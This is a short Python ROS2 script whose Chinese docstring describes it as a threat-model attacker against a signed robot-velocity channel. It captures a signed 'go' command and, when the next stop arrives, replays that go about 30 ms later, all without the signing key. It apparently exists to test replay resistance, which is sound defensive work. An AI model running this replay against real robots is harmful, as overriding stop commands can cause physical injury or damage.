"""威脅模型內攻擊者：擷取 signed go，看到其後的 stop 就在 30ms 後重放那筆 go（不持私鑰）。"""
import time
import rclpy
from reb_common import SignedTwist, qos
rclpy.init(); n = rclpy.create_node('replayer')
pub = n.create_publisher(SignedTwist, '/cmd_vel/signed', qos(100))
st = {'go': None, 'fire': 0.0}
def on(m):
    if m.command.linear.x > 0: st['go'] = m
    elif st['go'] is not None and m.sequence == st['go'].sequence + 1: st['fire'] = time.time() + 0.03
n.create_subscription(SignedTwist, '/cmd_vel/signed', on, qos())
while rclpy.ok():
    if st['fire'] and time.time() >= st['fire']:
        pub.publish(st['go']); st['fire'] = 0.0; st['go'] = None
    try: rclpy.spin_once(n, timeout_sec=0.002)
    except Exception: break
